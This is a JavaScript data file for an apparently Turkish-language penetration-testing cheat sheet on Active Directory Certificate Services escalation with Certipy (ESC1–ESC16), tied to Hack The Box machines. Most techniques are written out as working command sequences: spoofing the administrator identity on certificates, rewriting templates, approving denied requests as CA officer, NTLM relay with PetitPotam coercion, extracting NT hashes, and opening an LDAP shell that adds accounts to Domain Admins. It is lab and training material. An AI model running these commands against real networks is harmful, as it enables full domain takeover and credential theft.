/* Section 7 — AD CS (ADCS) domain escalation via Certipy (ESC1–ESC16) */
window.GW.push({
  id: "adcs",
  num: 7,
  navTitle: "AD CS (Certipy)",
  title: "AD CS (ADCS) — Certipy",
  stage: "privesc",
  intro:
    "<p><b>AD Certificate Services (AD CS)</b> = kurumsal PKI. Bir <i>Certificate Authority (CA)</i>, " +
    "<b>şablonlara (templates)</b> göre kullanıcı/bilgisayarlara sertifika basar. Sorun şu: bir sertifikanın " +
    "<code>SAN</code> (Subject Alternative Name) alanı <b>“ben kimim”</b> bilgisini taşır ve Windows, " +
    "<b>PKINIT</b> (sertifika ile Kerberos ön-kimlik doğrulama) sayesinde sertifikayı <b>parola yerine</b> kabul eder. " +
    "Yani düşük yetkili bir kullanıcı, yanlış yapılandırılmış bir şablondan <b>SAN=administrator</b> yazan bir " +
    "sertifika alabilirse → o sertifikayla <b>Domain Admin TGT</b> çeker. Parola/hash gerekmez, hashcat gerekmez.</p>" +
    "<p>Bu yanlış-yapılandırmalara SpecterOps <b>ESC1…ESC16</b> adını verdi. Bir sertifika en büyük " +
    "kozdur çünkü <b>uzun ömürlüdür</b> (genelde 1 yıl), parola değişse bile geçerli kalır ve <b>UnPAC-the-Hash</b> " +
    "ile NT hash’e çevrilebilir. Araç: <b>Certipy</b> (ly4k). Refleks: <code>certipy find -vulnerable</code> → " +
    "hangi ESC var gör → ilgili tekniğe geç.</p>",
  callouts: [
    { kind: "tip", text: "**Refleks sırası:** (1) `certipy find -vulnerable -stdout` → hangi ESC işaretli? (2) ESC1/ESC6 en kolay → `certipy req -upn administrator`. (3) `.pfx` aldıysan `certipy auth -pfx` → TGT + NT hash tek komutta. BloodHound'a beslemek için `certipy find -bloodhound` ile `.zip` üret." },
    { kind: "warn", text: "**StrongCertificateBindingEnforcement (KB5014754, May 2022):** Yamalı DC'lerde SAN spoof’u (ESC1/ESC6) tek başına yetmeyebilir; sertifikaya hedefin **SID**'i gömülü değilse eşleşme başarısız olur. Çözüm: `certipy req ... -sid $DOMAIN_SID` ile SID ekle, ya da SID'e ihtiyaç duymayan **ESC9/ESC10/ESC14/ESC16** yollarını kullan. PKINIT ayrıca **clock skew**'e duyarlıdır → `sudo ntpdate $DC_IP` (bkz. [[kerberos]])." }
  ],
  tables: [
    {
      title: "ESC1–ESC16 Özet — “bu işaretlendiyse → şunu yap”",
      headers: ["ESC", "Zafiyet", "Tetikleyici", "İstismar"],
      rows: [
        ["**ESC1**", "Enrollee supplies subject + Client Auth", "Şablon `ENROLLEE_SUPPLIES_SUBJECT` + Client Authentication EKU + düşük yetkili enroll", "`certipy req -upn administrator@$DOMAIN`"],
        ["**ESC2**", "Any Purpose / no EKU (SubCA)", "EKU = Any Purpose (`2.5.29.37.0`) veya EKU yok", "İstenilen amaçla kullan; enrollment agent gibi `-on-behalf-of`"],
        ["**ESC3**", "Enrollment Agent EKU", "Certificate Request Agent EKU `1.3.6.1.4.1.311.20.2.1`", "Agent cert al → `-on-behalf-of 'CORP\\administrator'`"],
        ["**ESC4**", "Şablon ACL'i zayıf", "Şablon üzerinde `WriteOwner/WriteDacl/GenericWrite`", "`certipy template -write-default-configuration` → ESC1"],
        ["**ESC5**", "PKI AD nesne ACL'i zayıf", "CA bilgisayar nesnesi / OID container üzerinde Write", "Nesneyi ele geçir → CA'yı yeniden yapılandır"],
        ["**ESC6**", "`EDITF_ATTRIBUTESUBJECTALTNAME2`", "CA bayrağı açık → SAN her şablonda onurlandırılır", "Herhangi şablon + `-upn administrator@$DOMAIN`"],
        ["**ESC7**", "CA ACL'i zayıf (ManageCA/Officer)", "`Manage CA` veya `Manage Certificates` hakkı", "`certipy ca -add-officer` → SubCA issue, ya da ESC6 aç"],
        ["**ESC8**", "HTTP/RPC web enrollment relay", "`certsrv` web enrollment, EPA yok", "`certipy relay` + coerce (PetitPotam) → DC cert"],
        ["**ESC9**", "No security extension", "`CT_FLAG_NO_SECURITY_EXTENSION` + kurban üzerinde GenericWrite", "Kurbanın UPN'ini hedefe çevir → enroll → auth"],
        ["**ESC10**", "Zayıf cert eşleme (registry)", "`StrongCertificateBindingEnforcement=0` / Schannel weak map", "UPN swap (ESC9 gibi ama şablon bayrağı gerekmez)"],
        ["**ESC11**", "RPC enrollment relay", "`IF_ENFORCEENCRYPTICERTREQUEST` kapalı (packet privacy yok)", "`certipy relay -target rpc://<CA>`"],
        ["**ESC12**", "CA anahtarı HSM'de açık (YubiHSM)", "CA private key HSM'de + PIN erişilebilir", "CA key'i oku → **Golden Certificate** forge"],
        ["**ESC13**", "Issuance policy → grup bağı", "Policy'de `msDS-OIDToGroupLink` ayrıcalıklı gruba bağlı", "Şablonu enroll et → token'a grup SID'i düşer"],
        ["**ESC14**", "Zayıf explicit eşleme", "Kurbanda `altSecurityIdentities` yazma hakkı", "Kendi sertifikanı hedef hesaba explicit map et"],
        ["**ESC15 (EKUwu)**", "CVE-2024-49019 — v1 şablon + App Policies", "Şema v1 şablon + enrollee-supplies-subject", "Application Policy (Client Auth) enjekte et → ESC1/ESC3"],
        ["**ESC16**", "Security extension CA'da global kapalı", "CA `szOID_NTDS_CA_SECURITY_EXT`'i tüm şablonlarda devre dışı", "UPN swap (ESC9/ESC10 gibi ama CA genelinde)"]
      ]
    }
  ],
  techniques: [
    {
      id: "certipy-find",
      title: "Zafiyet Taraması — certipy find -vulnerable",
      term: "certipy find",
      when: "Geçerli bir düşük yetkili domain cred'in var (parola veya hash). Ortamda AD CS/CA olup olmadığını ve savunmasız (ESC) şablon bulunup bulunmadığını görmek istiyorsun. nmap'te 445/389/9389 açık, [[recon]] bitti.",
      prereq: "Herhangi bir geçerli domain kullanıcısı (auth'lu LDAP okuma yeter). CA/PKI enterprise'da yayınlanmış olmalı (Configuration NC → Public Key Services).",
      commands: [
        { label: "certipy", code: "# 1) SADECE savunmasız şablonları listele (en hızlı sinyal)\ncertipy find -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -vulnerable -stdout\n\n# hash ile (pass-the-hash):\ncertipy find -u $USER@$DOMAIN -hashes $HASH -dc-ip $DC_IP -vulnerable -stdout" },
        { label: "certipy", code: "# 2) etkin (enabled) tüm şablonlar + CA'lar + tam JSON/BloodHound çıktısı\ncertipy find -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -enabled -stdout\n\n# BloodHound'a beslenecek zip üret (CA ACL'lerini de görürsün)\ncertipy find -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -bloodhound\n# çıktı: *_Certipy.zip  ->  BloodHound'a import et" }
      ],
      output: "Çıktıda `[!] Vulnerabilities` bloğu: ör. `ESC1 : 'CORP.LOCAL\\Domain Users' can enroll, enrollee supplies subject and template allows client authentication`. Ayrıca CA adı (`CORP-CA`), CA host FQDN, `Enrollment Rights`, EKU listesi ve `User Enrollable Principals`. Hangi ESC'nin tetiklendiği açıkça yazar.",
      next: "İşaretli ESC'ye göre dallan: **ESC1** görürsün → sıradaki teknik; **ESC4** → template write; **ESC6** → CA bayrağı; **ESC7** → CA ACL; **ESC8** → relay. CA adını ve şablon adını not al (sonraki komutlarda `-ca` ve `-template`).",
      stuck: "`Got error while trying to resolve` → `-dc-ip $DC_IP` ekle ve FQDN'i `/etc/hosts`'a yaz. Hiç CA çıkmıyorsa PKI yayınlanmamış olabilir (enterprise CA yok, sadece standalone). Clock skew hatası → `sudo ntpdate $DC_IP`. LDAP bağlanmıyorsa `-scheme ldaps` veya Kerberos için `-k -no-pass` dene.",
      boxes: ["Certified", "Escape", "EscapeTwo", "Authority", "Manager"],
      deeper: "SpecterOps → Certified Pre-Owned · Certipy Wiki (ly4k)"
    },
    {
      id: "esc1",
      title: "ESC1 — Enrollee Supplies Subject (SAN spoof → DA)",
      term: "ESC1 req -upn",
      when: "certipy find çıktısında `ESC1` işaretli: şablon `Enrollee Supplies Subject` (`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) + `Client Authentication` EKU + `Domain Users` enroll edebiliyor. Bu en klasik ve en kolay yol.",
      prereq: "Düşük yetkili domain cred (parola/hash). CA adı + savunmasız şablon adı (find'dan). Enroll hakkı senin kullanıcında olmalı.",
      commands: [
        { label: "certipy", code: "# SAN'ı administrator yapıp sertifika iste\ncertipy req \\\n  -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -ca 'CORP-CA' -template 'VulnTemplate' \\\n  -upn administrator@$DOMAIN\n# -> administrator.pfx yazılır\n\n# KB5014754 yamalı DC'de SID de gerekebilir:\ncertipy req -u $USER@$DOMAIN -p $PASS -ca 'CORP-CA' -template 'VulnTemplate' \\\n  -upn administrator@$DOMAIN -sid $DOMAIN_SID-500" },
        { label: "certipy", code: "# .pfx ile PKINIT -> TGT + NT hash (tek komut)\ncertipy auth -pfx administrator.pfx -dc-ip $DC_IP\n# çıktı:\n#   [*] Got TGT  -> administrator.ccache\n#   [*] Got hash for 'administrator@corp.local': aad3b435...:<nthash>\n\nexport KRB5CCNAME=administrator.ccache\n# artık DCSync / evil-winrm -k / secretsdump -k çalışır" }
      ],
      output: "`administrator.pfx` üretilir; `certipy auth` PKINIT ile TGT (`.ccache`) VE administrator NT hash döndürür. `KRB5CCNAME` set edip Kerberos ile her yere gidebilirsin.",
      next: "NT hash/TGT ile → [[dumping]] (secretsdump/DCSync), [[domainpriv]] (DCSync ile krbtgt → Golden Ticket) veya doğrudan `evil-winrm -i $DC_IP -u administrator -H <nthash>`. Full zincir için [[fullchain]].",
      stuck: "`KDC_ERR_CLIENT_NAME_MISMATCH` / `certificate mapping` hatası → DC yamalı, `-sid` ekle (find çıktısındaki `Object SID`) veya ESC9/ESC10/ESC16'ya geç. `KRB_AP_ERR_SKEW` → `sudo ntpdate $DC_IP`. `template not found` → tam şablon adını find'dan kopyala (displayName değil, cn). `-upn administrator` domain'de yoksa gerçek admin adını kullan.",
      boxes: ["Escape", "EscapeTwo", "Authority", "Fluffy"],
      deeper: "SpecterOps → ESC1 · HackTricks → AD CS Domain Escalation"
    },
    {
      id: "esc2-esc3",
      title: "ESC2 / ESC3 — Any Purpose & Enrollment Agent",
      term: "ESC2 / ESC3 on-behalf-of",
      when: "find'da `ESC2` (Any Purpose EKU / EKU yok) veya `ESC3` (Certificate Request Agent EKU) işaretli. ESC2 sertifikası her amaç için geçerlidir; ESC3 sertifikası ise <b>başkası adına</b> (on-behalf-of) enroll yetkisi verir.",
      prereq: "Düşük yetkili cred + enroll hakkı. ESC3 için ayrıca ortamda enroll edilebilen bir kullanıcı şablonu (ör. `User`) olmalı ki agent cert ile onun adına istek yapabilesin.",
      commands: [
        { label: "certipy", code: "# ESC3: 1) Enrollment Agent sertifikasını al\ncertipy req -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -ca 'CORP-CA' -template 'VulnEnrollAgent'\n# -> $USER.pfx  (bu bir 'agent' sertifikası)\n\n# 2) Agent cert ile administrator ADINA normal 'User' şablonundan cert iste\ncertipy req -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -ca 'CORP-CA' -template 'User' \\\n  -on-behalf-of 'CORP\\administrator' -pfx $USER.pfx\n# -> administrator.pfx" },
        { label: "certipy", code: "# ESC2: Any Purpose / no-EKU sertifikası her amaçla kullanılabilir\n# çoğu zaman ESC3 gibi enrollment-agent olarak kötüye kullanılır:\ncertipy req -u $USER@$DOMAIN -p $PASS -ca 'CORP-CA' -template 'AnyPurposeTpl'\ncertipy req -u $USER@$DOMAIN -p $PASS -ca 'CORP-CA' -template 'User' \\\n  -on-behalf-of 'CORP\\administrator' -pfx $USER.pfx\n\n# her iki durumda da sonuç:\ncertipy auth -pfx administrator.pfx -dc-ip $DC_IP" }
      ],
      output: "Agent/Any-Purpose sertifikası (`$USER.pfx`) + on-behalf-of ile üretilen `administrator.pfx`. `certipy auth` → administrator TGT + NT hash.",
      next: "administrator.pfx → [[dumping]] / [[domainpriv]]. ESC3 aynı zamanda başka yüksek yetkili hesaplar için tekrar kullanılabilir (her hedef için `-on-behalf-of` değiştir).",
      stuck: "`Certificate request agent` reddedilirse şablonun 'Application Policy: Certificate Request Agent' gerçekten var mı kontrol et. `-on-behalf-of` formatı `DOMAIN\\user` (NetBIOS + ters bölü). Hedef 'User' şablonu enroll edilemiyorsa başka bir client-auth şablonu seç.",
      boxes: ["Vintage", "TheFrizz", "Escape"],
      deeper: "SpecterOps → ESC2/ESC3 · Certipy Wiki → on-behalf-of"
    },
    {
      id: "esc4",
      title: "ESC4 — Şablon Üzerinde Yazma Hakkı → ESC1'e Çevir",
      term: "ESC4 template rewrite",
      when: "find'da `ESC4` işaretli: bir şablon üzerinde `WriteOwner`, `WriteDacl` veya `GenericWrite` hakkın var. Şablon şu an güvenli olsa bile onu <b>ESC1-savunmasız</b> hale getirebilirsin.",
      prereq: "Şablon nesnesinde yazma hakkı (BloodHound/[[acl]] ile teyit). Yazma → ESC1'e çevir → enroll et. İşin bitince eski haline döndür (temizlik!).",
      commands: [
        { label: "certipy", code: "# ÖNCE mevcut yapılandırmayı yedekle, SONRA savunmasız yap\ncertipy template -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -template 'ESC4Template' -save-configuration esc4-backup.json\n\n# şablonu ESC1 gibi (enrollee-supplies-subject + client auth, herkes enroll) yaz\ncertipy template -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -template 'ESC4Template' -write-default-configuration" },
        { label: "certipy", code: "# artık ESC1 istismarı: SAN=administrator ile iste\ncertipy req -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -ca 'CORP-CA' -template 'ESC4Template' -upn administrator@$DOMAIN\ncertipy auth -pfx administrator.pfx -dc-ip $DC_IP\n\n# TEMİZLİK: şablonu eski haline döndür\ncertipy template -u $USER@$DOMAIN -p $PASS \\\n  -template 'ESC4Template' -write-configuration esc4-backup.json" }
      ],
      output: "Şablon geçici olarak ESC1 olur; `administrator.pfx` + `certipy auth` ile DA TGT/hash. `-save-configuration` yedeği ile ortamı geri alırsın.",
      next: "ESC1 çıktısı gibi → [[dumping]] / [[domainpriv]]. Şablon ACL'i başka hesaplarda da varsa [[acl]] ile diğer WriteOwner/GenericWrite yollarını tara.",
      stuck: "`Access denied` yazarsa gerçekten yazma hakkın var mı? WriteOwner varsa `certipy template -write-default-configuration` bunu genelde tek başına halleder; olmazsa [[acl]] içindeki `owneredit`/`dacledit` (impacket) ile önce sahipliği/DACL'i düzelt. Yaptığın değişikliği replikasyon gecikmesi yüzünden hemen görmeyebilirsin — birkaç saniye bekle.",
      boxes: ["EscapeTwo", "Escape"],
      deeper: "SpecterOps → ESC4 · Certipy Wiki → template"
    },
    {
      id: "esc6",
      title: "ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2 (CA SAN bayrağı)",
      term: "ESC6 CA flag",
      when: "find'da `ESC6` işaretli: CA'da `EDITF_ATTRIBUTESUBJECTALTNAME2` bayrağı açık. Bu bayrak, <b>herhangi bir şablonda</b> istemcinin SAN belirtmesine izin verir — yani şablon ESC1 olmasa bile SAN spoof yapabilirsin.",
      prereq: "Düşük yetkili cred + enroll edebildiğin herhangi bir client-auth şablonu (ör. yerleşik `User`). Ekstra ACL gerekmez, bayrak CA genelinde etkilidir.",
      commands: [
        { label: "certipy", code: "# herhangi bir (client-auth) şablonda SAN=administrator iste\ncertipy req -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -ca 'CORP-CA' -template 'User' \\\n  -upn administrator@$DOMAIN\n# CA, EDITF bayrağı yüzünden SAN'ı onurlandırır -> administrator.pfx\n\ncertipy auth -pfx administrator.pfx -dc-ip $DC_IP" }
      ],
      output: "`User` gibi masum bir şablondan bile `administrator.pfx`. `certipy auth` → DA TGT + NT hash.",
      next: "ESC1 ile aynı → [[dumping]] / [[domainpriv]]. ESC6, ESC7'nin (ManageCA) ikinci adımı olarak da kullanılır: CA'ya erişimin varsa bu bayrağı sen açabilirsin.",
      stuck: "SAN yok sayılıyorsa DC KB5014754 yamalı olabilir → `-sid` ekle veya ESC9/ESC16'ya geç. ESC6 modern yamada (May 2022) SAN spoof'u kırılır; lab/yamasız ortamda güvenilirdir.",
      boxes: ["Escape", "Sequel"],
      deeper: "SpecterOps → ESC6 · HackTricks → AD CS"
    },
    {
      id: "esc7",
      title: "ESC7 — CA ManageCA/Officer Hakkı (SubCA issue)",
      term: "ESC7 ManageCA",
      when: "find'da `ESC7` işaretli: CA nesnesi üzerinde `Manage CA` (CA Administrator) veya `Manage Certificates` (Officer) hakkın var. CA yönetim yetkisini iki yola çevirebilirsin: (a) reddedilen isteği <b>officer olarak onayla</b>, (b) ESC6 bayrağını <b>sen aç</b>.",
      prereq: "CA üzerinde ManageCA veya Officer hakkı (BloodHound/[[acl]]). Yerleşik `SubCA` şablonu (client-auth + enrollee-supplies-subject; enroll herkese kapalı ama officer onaylarsa geçer).",
      commands: [
        { label: "certipy", code: "# Yol A (ManageCA): kendini officer yap + SubCA şablonunu CA'da etkinleştir\ncertipy ca -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -ca 'CORP-CA' -add-officer $USER\ncertipy ca -u $USER@$DOMAIN -p $PASS -ca 'CORP-CA' -enable-template 'SubCA'" },
        { label: "certipy", code: "# SubCA'dan SAN=administrator iste -> DENIED olur ama Request ID verir\ncertipy req -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -ca 'CORP-CA' -template 'SubCA' -upn administrator@$DOMAIN\n# -> [-] Request denied. Request ID: 785  (bu ID'yi al)\n\n# Officer olarak reddedilen isteği ONAYLA, sonra sertifikayı ÇEK\ncertipy ca -u $USER@$DOMAIN -p $PASS -ca 'CORP-CA' -issue-request 785\ncertipy req -u $USER@$DOMAIN -p $PASS -ca 'CORP-CA' -retrieve 785\n# -> administrator.pfx\ncertipy auth -pfx administrator.pfx -dc-ip $DC_IP" }
      ],
      output: "`-issue-request` sonrası reddedilen istek onaylanır; `-retrieve` ile `administrator.pfx` gelir. `certipy auth` → DA TGT + NT hash. Alternatif: `certipy ca -ca 'CORP-CA' -enable-attributesubjectaltname2` ile EDITF bayrağını açıp ESC6'ya düşürmek.",
      next: "ESC1/ESC6 gibi → [[dumping]] / [[domainpriv]]. Manager kutusu bunun kanonik örneğidir (JuicyPotato yerine ESC7 → DA).",
      stuck: "`-add-officer` başarısızsa yalnızca 'Manage Certificates' (Officer) hakkın var demektir → officer eklemeyi atla, doğrudan `-issue-request` kullan (zaten officer'sın). `SubCA` şablonu enable edilemiyorsa ManageCA hakkın yoktur. Request ID'yi doğru kopyaladığından emin ol.",
      boxes: ["Manager"],
      deeper: "SpecterOps → ESC7 · Certipy Wiki → ca -issue-request"
    },
    {
      id: "esc8",
      title: "ESC8 — HTTP/RPC Web Enrollment Relay (+ coerce)",
      term: "ESC8 relay",
      when: "find'da `ESC8` işaretli veya CA'da `Web Enrollment` (`http://<CA>/certsrv`) açık ve EPA (channel binding) yok. Bir makineyi (genelde DC) kimlik doğrulamaya <b>zorlar</b> (coerce), NTLM'i CA web enrollment'a relay edersin → DC'nin sertifikasını alırsın.",
      prereq: "Ağ konumu (relay listener). Coerce için bir tetikleyici: PetitPotam (MS-EFSRPC), PrinterBug (MS-RPRN) veya Coercer. SMB signing DC tarafını kurtarmaz (bu HTTP relay). Hedef: DomainController şablonu.",
      commands: [
        { label: "certipy", code: "# 1) Relay dinleyicisini CA web enrollment'a yönelt\ncertipy relay -target 'http://CA01.$DOMAIN/certsrv/certfnsh.asp' \\\n  -template 'DomainController'\n# (ncacn_http/593 için ESC11:  -target 'rpc://CA01.$DOMAIN')" },
        { label: "coerce", code: "# 2) BAŞKA terminalde: DC'yi bize doğru auth olmaya zorla (bkz. [[delegation]] coerce)\npython3 PetitPotam.py -u $USER -p $PASS $LHOST $DC_IP\n#   ya da:\ncoercer coerce -u $USER -p $PASS -d $DOMAIN -t $DC_IP -l $LHOST\n\n# relay -> DC$ makine hesabı sertifikası (dc.pfx) düşer, sonra:\ncertipy auth -pfx dc.pfx -dc-ip $DC_IP\n# DC$ makine hesabıyla DCSync mümkündür (bkz. [[dumping]])" }
      ],
      output: "Coerce başarılıysa relay penceresinde `Got certificate with UPN 'DC01$@corp.local'` → `dc.pfx`. `certipy auth` ile DC$ TGT + hash. DC makine hesabı → DCSync → krbtgt.",
      next: "DC$ TGT ile [[dumping]] → `secretsdump -k` / DCSync → krbtgt hash → [[domainpriv]] Golden Ticket. Coerce detayları ve S4U için [[delegation]].",
      stuck: "Coerce çalışmıyorsa başka metod dene (PrinterBug/DFSCoerce/ShadowCoerce). Relay `EPA` hatası verirse (`certsrv` HTTPS + channel binding) → ESC8 kapalı; RPC (ESC11) veya başka ESC'ye geç. Firewall LHOST'a geri bağlantıyı kesiyorsa VPN/tun0 IP'ni `$LHOST` yap.",
      boxes: ["Authority"],
      deeper: "SpecterOps → ESC8 · PetitPotam (topotam) · dirkjanm → NTLM relay"
    },
    {
      id: "esc9-esc13",
      title: "ESC9 / ESC10 / ESC13 — No Security Ext & Policy Group Link",
      term: "ESC9/ESC10/ESC13",
      when: "find'da `ESC9`/`ESC10` (zayıf sertifika eşlemesi — SID güvenlik uzantısı yok) veya `ESC13` (issuance policy ayrıcalıklı gruba bağlı) işaretli. Bunlar KB5014754 yamalı ortamlarda ESC1 çalışmadığında altın yoldur.",
      prereq: "ESC9/ESC10: bir kurban hesap üzerinde `GenericWrite`/`GenericAll` (UPN'ini değiştirmek için) VE kurbanın enroll edebildiği şablon. ESC13: enroll edebildiğin, policy'si gruba bağlı şablon (ekstra ACL gerekmez).",
      commands: [
        { label: "certipy", code: "# ESC9/ESC10: kurbanın UPN'ini hedefe çevir (SID uzantısı basılmaz)\ncertipy account update -u $USER@$DOMAIN -p $PASS \\\n  -user victim -upn administrator\n\n# kurban olarak (shadow cred/known hash ile) savunmasız şablonu enroll et\ncertipy req -u victim@$DOMAIN -hashes <victim_nt_hash> \\\n  -ca 'CORP-CA' -template 'ESC9-Template'\n# -> administrator.pfx  (SAN administrator, ama SID yok)\n\n# UPN'i geri al (temizlik) ve sertifikayla kimlik doğrula\ncertipy account update -u $USER@$DOMAIN -p $PASS -user victim -upn victim@$DOMAIN\ncertipy auth -pfx administrator.pfx -dc-ip $DC_IP -domain $DOMAIN" },
        { label: "certipy", code: "# ESC13: policy'si ayrıcalıklı gruba bağlı şablonu enroll et\ncertipy req -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP \\\n  -ca 'CORP-CA' -template 'ESC13-Template'\ncertipy auth -pfx $USER.pfx -dc-ip $DC_IP\n# -> alınan token, msDS-OIDToGroupLink'teki grubun SID'ini içerir\n#    (ör. sertifika seni etkin olarak o gruba üye yapar)" }
      ],
      output: "ESC9/ESC10: SID uzantısı olmayan `administrator.pfx`; yamalı DC UPN'e göre eşler → administrator olarak auth. ESC13: token'da fazladan grup SID'i (ör. bir yerel/domain admin grubu).",
      next: "administrator/grup erişimi → [[dumping]] / [[domainpriv]]. Certified (HTB) kutusu ESC9'un kanonik örneğidir (shadow credentials [[acl]] → GenericWrite → ESC9 → DA).",
      stuck: "ESC9'da `certipy auth` yanlış hesabı çözerse `-domain $DOMAIN` ve doğru `-username` ver. Kurban UPN'i değiştirilemiyorsa gerçekten Write hakkın var mı ([[acl]])? `administrator` UPN'i çakışıyorsa (@domain'siz) sadece `administrator` sam-adını kullan. Yaptığın UPN değişikliğini MUTLAKA geri al.",
      boxes: ["Certified", "TheFrizz", "Manager"],
      deeper: "SpecterOps → ESC9/ESC13 · Certipy Wiki → account update"
    },
    {
      id: "cert-auth-unpac",
      title: "Certificate → PKINIT → TGT → UnPAC-the-Hash",
      term: "certipy auth (UnPAC)",
      when: "Elinde herhangi bir yoldan (ESC1–ESC16) bir `.pfx`/`.pem` var. Onu Kerberos TGT'ye VE hesabın NT hash'ine çevirmek istiyorsun. Bu adım tüm ESC yollarının ortak finalidir.",
      prereq: "Geçerli bir kimlik sertifikası (`.pfx`). DC'de KDC PKINIT desteği (çoğu enterprise CA ortamında vardır). Clock skew < 5 dk.",
      commands: [
        { label: "certipy", code: "# PKINIT ile TGT al + UnPAC-the-Hash ile NT hash çıkar (tek komut)\ncertipy auth -pfx administrator.pfx -dc-ip $DC_IP\n# çıktı:\n#   [*] Using principal: administrator@corp.local\n#   [*] Trying to get TGT...\n#   [*] Saved credential cache to 'administrator.ccache'\n#   [*] Got hash for 'administrator@corp.local': aad3b435b51404eeaad3b435b51404ee:<nthash>\n\n# TGT'yi kullan (Kerberos ile her yere):\nexport KRB5CCNAME=administrator.ccache\nnetexec smb $DC_HOST -k --use-kcache" },
        { label: "certipy", code: "# .pfx parola korumalıysa çöz / farklı hesap adı ver:\ncertipy auth -pfx user.pfx -username administrator -domain $DOMAIN -dc-ip $DC_IP\n\n# NT hash ile pass-the-hash (hashcat GEREKMEZ — hash zaten elde):\nevil-winrm -i $DC_IP -u administrator -H <nthash>\nnetexec smb $DC_IP -u administrator -H <nthash>" }
      ],
      output: "`.ccache` (TGT) + hesabın NT hash'i (`UnPAC-the-Hash` — TGT'nin PAC'ından U2U ile çıkarılır). Hash sayesinde parola kırmaya gerek yok; PtH/OverPass-the-Hash serbest.",
      next: "TGT/hash ile → [[dumping]] (secretsdump/DCSync), [[domainpriv]] (krbtgt → Golden Ticket), veya [[fullchain]] finali. Kerberos ile araç kullanımı için [[kerberos]].",
      stuck: "`KDC_ERR_PADATA_TYPE_NOSUPP` → DC'de PKINIT yok (KDC sertifikası yok) → bu durumda hash alamazsın; bunun yerine **Schannel/Pass-the-Cert** (sıradaki teknik) kullan. `KRB_AP_ERR_SKEW` → `sudo ntpdate $DC_IP`. `Name mismatch` → `-username`/`-domain` netleştir.",
      boxes: ["Certified", "Authority", "Escape", "EscapeTwo", "Fluffy"],
      deeper: "SpecterOps → UnPAC-the-Hash · dirkjanm → PKINIT & Kerberos"
    },
    {
      id: "pass-the-cert",
      title: "Pass-the-Cert — Sertifika ile LDAP/Schannel Shell",
      term: "passthecert.py / LDAP shell",
      when: "Elinde `.pfx` var ama PKINIT çalışmıyor (KDC PKINIT desteği yok, `KDC_ERR_PADATA_TYPE_NOSUPP`) — ör. ESC8 ile aldığın DC$/makine sertifikası. Sertifikayı Kerberos yerine <b>LDAPS (Schannel)</b> ile kimlik doğrulamada kullanırsın.",
      prereq: "Geçerli `.pfx` (özellikle makine/DC hesabı). DC'de LDAPS (636) açık. Genelde ele geçirdiğin hesabın domain nesneleri üzerinde yazma yetkisi olmalı (RBCD/shadow-cred/grup ekleme için).",
      commands: [
        { label: "certipy", code: "# .pfx'i ayrı cert + key dosyalarına böl (passthecert için)\ncertipy cert -pfx dc.pfx -nokey -out dc.crt\ncertipy cert -pfx dc.pfx -nocert -out dc.key" },
        { label: "passthecert", code: "# Schannel LDAP shell aç (Kerberos DEĞİL, TLS istemci sertifikası)\npython3 passthecert.py -action ldap-shell \\\n  -crt dc.crt -key dc.key -domain $DOMAIN -dc-ip $DC_IP\n# ldap-shell içinde:\n#   add_computer PWN Passw0rd!            # RBCD için makine ekle\n#   set_rbcd DC01$ PWN$                   # resource-based delegation kur\n#   add_user_to_group $USER 'Domain Admins'\n#   change_password Administrator NewP@ss1\n\n# ALTERNATİF: certipy'nin dahili LDAP shell'i\ncertipy auth -pfx dc.pfx -dc-ip $DC_IP -ldap-shell" }
      ],
      output: "LDAP/Schannel üzerinden interaktif shell. Buradan RBCD kur, kullanıcıyı Domain Admins'e ekle, parola sıfırla veya shadow credential yaz — hepsi sertifikanın verdiği yazma yetkisiyle.",
      next: "RBCD kurduysan → [[delegation]] (S4U → makineye admin). Grup eklediğin/parola sıfırladığın hesapla → [[dumping]] / [[domainpriv]]. Authority (HTB) kutusu bunun kanonik örneğidir (ESC1 pfx → pass-the-cert LDAP → RBCD → DA).",
      stuck: "`STARTTLS`/`Schannel` bağlanmıyorsa LDAPS (636) açık mı ve cert/key doğru eşleşiyor mu bak. `passthecert.py` yoksa `git clone AlmondOffSec/PassTheCert`. Yazma işlemi `insufficient access` verirse bu hesabın gerçekten o ACL'i yok — hedef nesneyi [[acl]]/BloodHound ile doğrula.",
      boxes: ["Authority", "Fluffy"],
      deeper: "AlmondOffSec → PassTheCert · Certipy Wiki → -ldap-shell"
    }
  ],
  tablesAfter: [
    {
      title: "Certipy Komut Refleks Kartı",
      headers: ["Amaç", "Komut", "Notu"],
      rows: [
        ["Zafiyet bul", "`certipy find -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -vulnerable -stdout`", "İlk refleks; ESC'leri işaretler"],
        ["BloodHound export", "`certipy find ... -bloodhound`", "CA ACL'lerini grafikte gör"],
        ["ESC1/ESC6 cert", "`certipy req ... -ca <CA> -template <tpl> -upn administrator@$DOMAIN`", "Yamalıysa `-sid` ekle"],
        ["ESC3 on-behalf", "`certipy req ... -template User -on-behalf-of 'CORP\\administrator' -pfx agent.pfx`", "Agent cert gerekir"],
        ["ESC4 rewrite", "`certipy template ... -write-default-configuration`", "Önce `-save-configuration`!"],
        ["ESC7 issue", "`certipy ca ... -issue-request <ID>` + `-retrieve <ID>`", "Officer/ManageCA"],
        ["ESC8 relay", "`certipy relay -target http://<CA>/certsrv/certfnsh.asp -template DomainController`", "+ coerce (PetitPotam)"],
        ["Cert → TGT+hash", "`certipy auth -pfx <file>.pfx -dc-ip $DC_IP`", "PKINIT + UnPAC-the-Hash"],
        ["Pass-the-Cert", "`certipy auth -pfx <file>.pfx -ldap-shell`", "PKINIT yoksa Schannel"]
      ]
    }
  ]
});
